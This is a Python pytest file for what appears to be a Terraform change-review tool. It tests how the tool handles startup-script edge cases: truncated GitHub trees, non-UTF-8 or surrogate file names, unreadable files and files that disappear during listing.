@pytest.mark.skipif(not _SERVER_APP, reason="install .[server,dev] for GitHub App tests")
def test_github_app_never_answers_safe_from_a_truncated_tree(harness):  # noqa: F811
    harness[2].truncated = True
    main = CASES["file"][0].encode()
    record, provider = _app(harness, main, main, {BASE: [("boot.sh", ONE.encode())], HEAD: [("boot.sh", ONE.encode())]})
    # The check is published as not checked, and fails.
    assert record.error == "github_tree_incomplete" and provider.checks[0]["conclusion"] == "failure"
    assert SAFE not in provider.comments[0]["body"]


_ODD = b"caf\xe9.sh"   # not UTF-8
_ODD_SHOWN = "caf\\xe9.sh"
_UNKNOWN_NAME = _server("user_data = file(var.x)", 'variable "x" {}\n')
_BOOT = _server('user_data = file("boot.sh")')


def _odd_file(folder: Path, text: str) -> None:
    with open(os.path.join(os.fsencode(folder), _ODD), "w", encoding="utf-8") as handle:
        handle.write(text)


def _git_args(repo: Path) -> list[str]:
    return ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]


def _odd_repository(tmp_path: Path, main: str) -> Path:
    repo = _repository(tmp_path, main, {"boot.sh": ONE}, {"boot.sh": ONE})
    _git(repo, "checkout", "-q", "base")
    _git(repo, "checkout", "-q", "-B", "base")
    _odd_file(repo / "infra", ONE)
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", "odd")
    _git(repo, "checkout", "-q", "main")
    _odd_file(repo / "infra", TWO)
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", "odd")
    return repo


def _every_format(args: list[str], tmp_path: Path) -> dict[str, str]:
    """The report in every format, which must be valid UTF-8 and parse where it is a document."""
    texts = {}
    for form in ("json", "sarif", "pr", "summary"):
        out = io.StringIO()
        assert run([*args, "--format", form], stream=out) in (0, 1), form
        texts[form] = out.getvalue()
        texts[form].encode("utf-8")
    json.loads(texts["json"]), json.loads(texts["sarif"])
    comment = tmp_path / "odd-comment.md"
    run([*args, "--comment-file", str(comment)], stream=io.StringIO())
    texts["comment"] = comment.read_bytes().decode("utf-8")
    return texts


def test_a_file_name_that_is_not_utf8_does_not_stop_the_check_in_folders(tmp_path):
    args = _folders(tmp_path, _BOOT, {"boot.sh": ONE}, {"boot.sh": ONE})
    _odd_file(tmp_path / "before", ONE)
    _odd_file(tmp_path / "after", TWO)
    assert _json(args)["decision"] == SAFE


def test_a_file_name_that_is_not_utf8_does_not_stop_the_check_in_git(tmp_path):
    assert _json(_git_args(_odd_repository(tmp_path, _BOOT)))["decision"] == SAFE


@pytest.mark.parametrize("mode", ["folders", "git"])
def test_a_script_whose_name_is_not_utf8_gives_review_with_a_printable_name(tmp_path, mode):
    if mode == "folders":
        args = _folders(tmp_path, _UNKNOWN_NAME, {}, {})
        _odd_file(tmp_path / "before", ONE)
        _odd_file(tmp_path / "after", TWO)
    else:
        args = _git_args(_odd_repository(tmp_path, _UNKNOWN_NAME))
    texts = _every_format(args, tmp_path)
    result = json.loads(texts["json"])
    assert result["decision"] == REVIEW
    title = next(f["title"] for f in result["new_findings"] if f["kind"] == "startup_script_changed")
    assert "caf" in title and all(c.isprintable() for c in title)
    for form, text in texts.items():
        assert "\udce9" not in text and "caf" in text, form


def _unreadable(path: Path) -> None:
    path.chmod(0)


@pytest.fixture
def restore_permissions(tmp_path):
    yield
    for path in tmp_path.rglob("*"):
        if not path.is_symlink():
            path.chmod(0o700)


_needs_permissions = pytest.mark.skipif(os.name == "nt" or os.geteuid() == 0,
                                        reason="file permissions do not stop root or Windows from reading")


@_needs_permissions
@pytest.mark.parametrize("what", ["file", "folder"])
@pytest.mark.parametrize("read", [False, True], ids=["not-read", "read"])
def test_an_unreadable_file_or_folder_counts_like_a_link_in_folders(tmp_path, restore_permissions, what, read):
    name = "private/boot.sh" if what == "folder" else "boot.sh"
    main = _server(f'user_data = file("{name}")' if read else 'user_data = file("other.sh")')
    args = _folders(tmp_path, main, {name: ONE, "other.sh": ONE}, {name: ONE, "other.sh": ONE})
    _unreadable(tmp_path / "after" / ("private" if what == "folder" else name))
    assert _json(args)["decision"] == (REVIEW if read else SAFE)


@_needs_permissions
def test_unreadable_files_in_the_working_tree_do_not_stop_the_check_in_git(tmp_path, restore_permissions):
    repo = _repository(tmp_path, _BOOT, {"boot.sh": ONE, "private/x.sh": ONE}, {"boot.sh": ONE, "private/x.sh": TWO})
    _unreadable(repo / "infra" / "boot.sh")
    _unreadable(repo / "infra" / "private")
    assert _json(_git_args(repo))["decision"] == SAFE


@pytest.mark.parametrize("read", [False, True], ids=["not-read", "read"])
def test_a_file_that_disappears_while_the_folder_is_listed_counts_like_a_link(tmp_path, monkeypatch, read):
    from blastradius.parser import script_files

    main = _server('user_data = file("gone.sh")' if read else 'user_data = file("boot.sh")')
    args = _folders(tmp_path, main, {"boot.sh": ONE, "gone.sh": ONE}, {"boot.sh": ONE, "gone.sh": ONE})
    walk = os.walk

    def vanishing(top, *rest, **options):
        for folder, folders, files in walk(top, *rest, **options):
            if Path(top).name == "after" and "gone.sh" in files:
                (Path(folder) / "gone.sh").unlink()
            yield folder, folders, files

    monkeypatch.setattr(script_files.os, "walk", vanishing)
    assert _json(args)["decision"] == (REVIEW if read else SAFE)
    assert script_files.folder_digests(tmp_path / "before").digests["gone.sh"] != script_files.LINK


def test_a_folder_that_disappears_while_it_is_listed_counts_like_a_link(tmp_path, monkeypatch):
    from blastradius.parser import script_files

    (tmp_path / "scripts").mkdir()
    (tmp_path / "scripts" / "boot.sh").write_text(ONE)
    walk = os.walk

    def vanishing(top, *rest, **options):
        for folder, folders, files in walk(top, *rest, **options):
            if Path(folder) == tmp_path:
                (tmp_path / "scripts" / "boot.sh").unlink()
                (tmp_path / "scripts").rmdir()
            yield folder, folders, files

    monkeypatch.setattr(script_files.os, "walk", vanishing)
    assert script_files.folder_digests(tmp_path).digests == {"scripts": script_files.LINK}


@pytest.mark.parametrize("name", [r"\ud800", r"\U0011FFFF", r"\udfffx"])
def test_a_name_with_half_a_letter_can_be_written_to_a_report(tmp_path, name):
    main = _server(f'user_data = file("{name}.sh")')
    repo = _repository(tmp_path, main, {"boot.sh": ONE}, {"boot.sh": TWO})
    args = ["--repo", str(repo), "--base", "base", "--head", "main", "--terraform-dir", "infra"]
    assert _json(args)["decision"] == SAFE   # it names another file
    json.dumps(_json(args), ensure_ascii=False).encode()
